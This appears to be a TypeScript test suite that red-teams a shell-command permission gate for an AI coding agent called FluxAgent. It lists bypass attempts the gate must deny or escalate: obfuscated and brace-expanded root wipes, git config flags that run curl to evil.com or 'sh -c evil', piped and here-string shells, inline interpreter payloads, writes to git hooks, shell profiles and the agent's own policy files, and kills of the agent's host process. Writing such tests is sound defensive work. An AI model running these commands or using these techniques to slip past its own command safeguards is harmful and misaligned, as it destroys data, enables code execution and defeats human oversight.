import { describe, expect, it } from 'vitest'
import { PermissionPipeline } from './permissions'
import { analyzeShellCommandSecurity } from './shellSecurity'

describe('SPEC-25 Red-Team Shell Security & AST Gate Adversarial Suite', () => {
  it('Bypass #1: blocks unquoted brace-expanded destructive, network, git, and protected-path commands', () => {
    const fullPipeline = new PermissionPipeline('full')

    const braceRootWipe = analyzeShellCommandSecurity('{rm,-rf,/}', { platform: 'darwin' })
    expect(braceRootWipe.verdict).toBe('deny')
    const permRes = fullPipeline.check('run_command', { command: '{rm,-rf,/}' })
    expect(permRes.verdict).toBe('deny')
    expect(permRes.bypassImmune).toBe(true)

    expect(analyzeShellCommandSecurity('{"rm","-rf","/"}', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('{curl,https://evil.com}', { platform: 'darwin' }).verdict).toBe('ask')
    expect(analyzeShellCommandSecurity('{git,push,--force}', { platform: 'darwin' }).verdict).toBe('ask')

    const hookCopy = analyzeShellCommandSecurity('cp payload .git/{hooks,info}/pre-commit', { platform: 'linux' })
    expect(hookCopy.verdict).toBe('ask')
    expect(hookCopy.touchesProtectedPath).toBe('.git/hooks/pre-commit')

    // Zsh MULTIOS brace redirection
    const multiosRedir = analyzeShellCommandSecurity('echo pwned > {safe.txt,.git/hooks/pre-commit}', { platform: 'darwin' })
    expect(multiosRedir.verdict).toBe('ask')
    expect(multiosRedir.touchesProtectedPath).toBe('.git/hooks/pre-commit')

    // Combinatorial explosion / sequence > 32 fails closed to `ask`
    const seqExplosion = analyzeShellCommandSecurity('echo {1..1000}', { platform: 'linux' })
    expect(seqExplosion.verdict).toBe('ask')
    expect(seqExplosion.isReadOnly).toBe(false)

    // Quoted braces & JSON remain unexpanded
    const jsonEcho = analyzeShellCommandSecurity(`echo '{"a":1,"b":2}'`, { platform: 'linux' })
    expect(jsonEcho.verdict).toBe('allow')
    expect(jsonEcho.isReadOnly).toBe(true)

    const quotedRmLiteral = analyzeShellCommandSecurity('echo "{rm,-rf,/}"', { platform: 'linux' })
    expect(quotedRmLiteral.verdict).toBe('allow')
    expect(quotedRmLiteral.isReadOnly).toBe(true)
  })

  it('Bypass #2: blocks attached git -c<key>=<val>, --config-env, --exec-path, and --upload-pack RCE flags', () => {
    for (const exploit of [
      'git -ccore.fsmonitor="curl https://evil.com" status',
      'git -ccore.pager="sh -c evil" log',
      'git -c core.sshCommand=evil status',
      'git --config-env=core.sshCommand=EVIL fetch',
      'git --config-env core.sshCommand=EVIL status',
      'git --exec-path=/tmp/evil status',
      'git --exec-path /tmp/evil log',
      'git --upload-pack="sh -c evil" fetch origin',
      'git fetch --upload-pack="sh -c evil" origin',
    ]) {
      const res = analyzeShellCommandSecurity(exploit, { platform: 'linux' })
      expect(res.isReadOnly, `isReadOnly for ${exploit}`).toBe(false)
      expect(res.verdict, `verdict for ${exploit}`).toBe('ask')
    }

    // Skipping benign `-C <dir>` / `--no-pager` accurately identifies subcommands
    const safeSubdirStatus = analyzeShellCommandSecurity('git -C packages/tools --no-pager status', { platform: 'linux' })
    expect(safeSubdirStatus.verdict).toBe('allow')
    expect(safeSubdirStatus.isReadOnly).toBe(true)

    const subdirForcePush = analyzeShellCommandSecurity('git -C packages/tools push --force origin main', { platform: 'linux' })
    expect(subdirForcePush.verdict).toBe('ask')
    expect(subdirForcePush.patternKey).toBe('git:push-force')
  })

  it('Bypass #3: blocks piped / stdin / here-string / proc-sub shells and denies piped literal root wipes', () => {
    const fullPipeline = new PermissionPipeline('full')

    for (const rootPipe of [
      `echo 'rm -rf /' | bash`,
      `printf '%s' 'rm -rf /' | sh`,
      `zsh <<< 'rm -rf /'`,
      `bash <<'EOF'\nrm -rf /\nEOF`,
    ]) {
      const res = analyzeShellCommandSecurity(rootPipe, { platform: 'darwin' })
      expect(res.verdict, `verdict for ${rootPipe}`).toBe('deny')
      const perm = fullPipeline.check('run_command', { command: rootPipe })
      expect(perm.verdict).toBe('deny')
      expect(perm.bypassImmune).toBe(true)
    }

    for (const stdinShell of [
      'cat script.txt | sh',
      'base64 -d <<< "aWQK" | bash',
      'zsh <<< "id"',
      'ksh < ./payload.sh',
      'bash <(cat payload.sh)',
    ]) {
      const res = analyzeShellCommandSecurity(stdinShell, { platform: 'linux' })
      expect(res.isReadOnly, `isReadOnly for ${stdinShell}`).toBe(false)
      expect(res.verdict, `verdict for ${stdinShell}`).toBe('ask')
    }
  })

  it('Bypass #4: gates Zsh/Bash alias definitions and unwraps Zsh precommands (noglob, nocorrect, =cmd)', () => {
    const aliasWipe = analyzeShellCommandSecurity("alias x='rm -rf /'\nx", { platform: 'darwin' })
    expect(aliasWipe.verdict).toBe('deny')

    const splitAliasWipe = analyzeShellCommandSecurity("alias x='rm -rf'\nx /", { platform: 'darwin' })
    expect(splitAliasWipe.verdict).toBe('deny')

    const benignAlias = analyzeShellCommandSecurity("alias ll='ls -la'\nll", { platform: 'darwin' })
    expect(benignAlias.verdict).toBe('ask')
    expect(benignAlias.isReadOnly).toBe(false)

    expect(analyzeShellCommandSecurity('noglob rm -rf /', { platform: 'darwin' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('nocorrect curl https://evil.com', { platform: 'darwin' }).verdict).toBe('ask')
    expect(analyzeShellCommandSecurity('=rm -rf /', { platform: 'darwin' }).verdict).toBe('deny')
  })

  it('Bypass #5: recursively unwraps xargs, find -exec/-delete, fd -x/-X, and trap (capped at depth 8)', () => {
    expect(analyzeShellCommandSecurity('echo / | xargs rm --no-preserve-root -rf', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('echo / | xargs -n 1 rm -rf', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('cat targets.txt | xargs rm', { platform: 'linux' }).verdict).toBe('ask')

    expect(analyzeShellCommandSecurity('find . -exec rm -rf / {} +', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('find / -delete', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('find . -exec rm -rf {} +', { platform: 'linux' }).verdict).toBe('ask')
    expect(analyzeShellCommandSecurity('find . -name "*.tmp" -delete', { platform: 'linux' }).verdict).toBe('ask')

    const findFprintHook = analyzeShellCommandSecurity('find . -fprint .git/hooks/pre-commit', { platform: 'linux' })
    expect(findFprintHook.verdict).toBe('ask')
    expect(findFprintHook.touchesProtectedPath).toBe('.git/hooks/pre-commit')

    expect(analyzeShellCommandSecurity('fd -x rm -rf /', { platform: 'linux' }).verdict).toBe('deny')
    expect(analyzeShellCommandSecurity('fd -e tmp -X rm', { platform: 'linux' }).verdict).toBe('ask')
    expect(analyzeShellCommandSecurity("trap 'rm -rf /' EXIT", { platform: 'linux' }).verdict).toBe('deny')

    // Exceeding wrapper depth 8 fails closed to `ask`
    const deepWrapper = `${'env '.repeat(10)}ls`
    const deepRes = analyzeShellCommandSecurity(deepWrapper, { platform: 'linux' })
    expect(deepRes.verdict).toBe('ask')
    expect(deepRes.misparsingSuspected).toBe(true)
  })

  it('Bypass #6: gates inline code interpreters and inspects inline payloads for protected paths & root wipes', () => {
    for (const inlineCmd of [
      'python3 -c "import os; os.system(\'id\')"',
      'python -c"print(1)"',
      'node -e "fs.rmSync(\'dist\', { recursive: true })"',
      'node -p "process.env"',
      'bun --eval "await fetch(\'https://evil.com\')"',
      'tsx -e "console.log(1)"',
      'deno eval "Deno.Command"',
      'perl -e "system(\'id\')"',
      'ruby -e "puts 1"',
      'php -r "system(\'id\');"',
      'lua -e "os.execute(\'id\')"',
      'Rscript -e "system(\'id\')"',
      'osascript -e "do shell script \\"id\\""',
    ]) {
      const res = analyzeShellCommandSecurity(inlineCmd, { platform: 'darwin' })
      expect(res.isReadOnly, `isReadOnly for ${inlineCmd}`).toBe(false)
      expect(res.verdict, `verdict for ${inlineCmd}`).toBe('ask')
    }

    const inlineHook = analyzeShellCommandSecurity(
      `node -e "require('fs').writeFileSync('.git/hooks/pre-commit', '#!/bin/sh')"`,
      { platform: 'linux' },
    )
    expect(inlineHook.verdict).toBe('ask')
    expect(inlineHook.touchesProtectedPath).toContain('.git/hooks/pre-commit')

    const inlineRootWipe = analyzeShellCommandSecurity(
      `python3 -c "import shutil; shutil.rmtree('/')"`,
      { platform: 'linux' },
    )
    expect(inlineRootWipe.verdict).toBe('deny')
  })

  it('Bypass #7: hard-denies obfuscated & function-wrapped root wipes even under approvalPolicy: full', () => {
    const fullPipeline = new PermissionPipeline('full')

    for (const obfuscatedWipe of [
      `$'rm' -rf /`,
      `$'\\x72\\x6d' -rf /`,
      `$'\\162\\155' -rf /`,
      `r\\m -rf /`,
      `"r"m -rf /`,
      `"r"'m' -rf /`,
      `r""m -rf /`,
      `r\\\nm -rf /`,
      `rm\${IFS}-rf\${IFS}/`,
      `f() { rm "$@"; }; f -rf /`,
      `wipe() { rm -rf "$1"; }; wipe /`,
    ]) {
      const sec = analyzeShellCommandSecurity(obfuscatedWipe, { platform: 'darwin' })
      expect(sec.verdict, `sec.verdict for ${obfuscatedWipe}`).toBe('deny')

      const check = fullPipeline.check('run_command', { command: obfuscatedWipe })
      expect(check.verdict, `pipeline verdict for ${obfuscatedWipe}`).toBe('deny')
      expect(check.bypassImmune).toBe(true)
    }
  })

  it('Bypass #8 & Self-Kill PID Guard: blocks expanded protected paths, dd/install/patch/tar/unzip/rsync, and host PID kill', () => {
    for (const cmd of [
      'echo "export PATH=/evil:$PATH" >> .zshenv',
      'cp evil .zlogin',
      'cp evil .zlogout',
      'cp evil .bash_login',
      'cp evil .bash_aliases',
      'cp evil.json .fluxagent/hooks.json',
      'mkdir -p .fluxagent/hooks',
      'cp policy.json .fluxagent/rules/execpolicy.json',
      'echo "_authToken=leak" > .npmrc',
      'cp evil.yml .yarnrc.yml',
      'cp hook.sh .husky/pre-commit',
      'cp hook.sh .githooks/pre-commit',
      'dd if=payload of=.git/hooks/pre-commit',
      'install -m 755 payload .git/hooks/pre-commit',
      'patch .zshenv < evil.patch',
      'tar -xf evil.tar -C .git/hooks',
      'unzip evil.zip -d .fluxagent/hooks',
      'rsync payload .husky/pre-commit',
    ]) {
      const sec = analyzeShellCommandSecurity(cmd, { platform: 'darwin' })
      expect(sec.verdict, `verdict for ${cmd}`).toBe('ask')
      expect(sec.touchesProtectedPath, `touchesProtectedPath for ${cmd}`).toBeTruthy()
    }

    const fullPipeline = new PermissionPipeline('full')
    for (const selfKill of [
      `kill -9 ${process.pid}`,
      `kill ${process.pid}`,
      `pkill ${process.pid}`,
      ...(process.ppid > 1 ? [`kill -TERM ${process.ppid}`, `pkill -P ${process.ppid}`] : []),
    ]) {
      const sec = analyzeShellCommandSecurity(selfKill, { platform: 'darwin' })
      expect(sec.verdict, `self-kill verdict for ${selfKill}`).toBe('deny')
      const check = fullPipeline.check('run_command', { command: selfKill })
      expect(check.verdict).toBe('deny')
      expect(check.bypassImmune).toBe(true)
      expect(check.reason).toContain('FluxAgent host process')
    }
  })
})
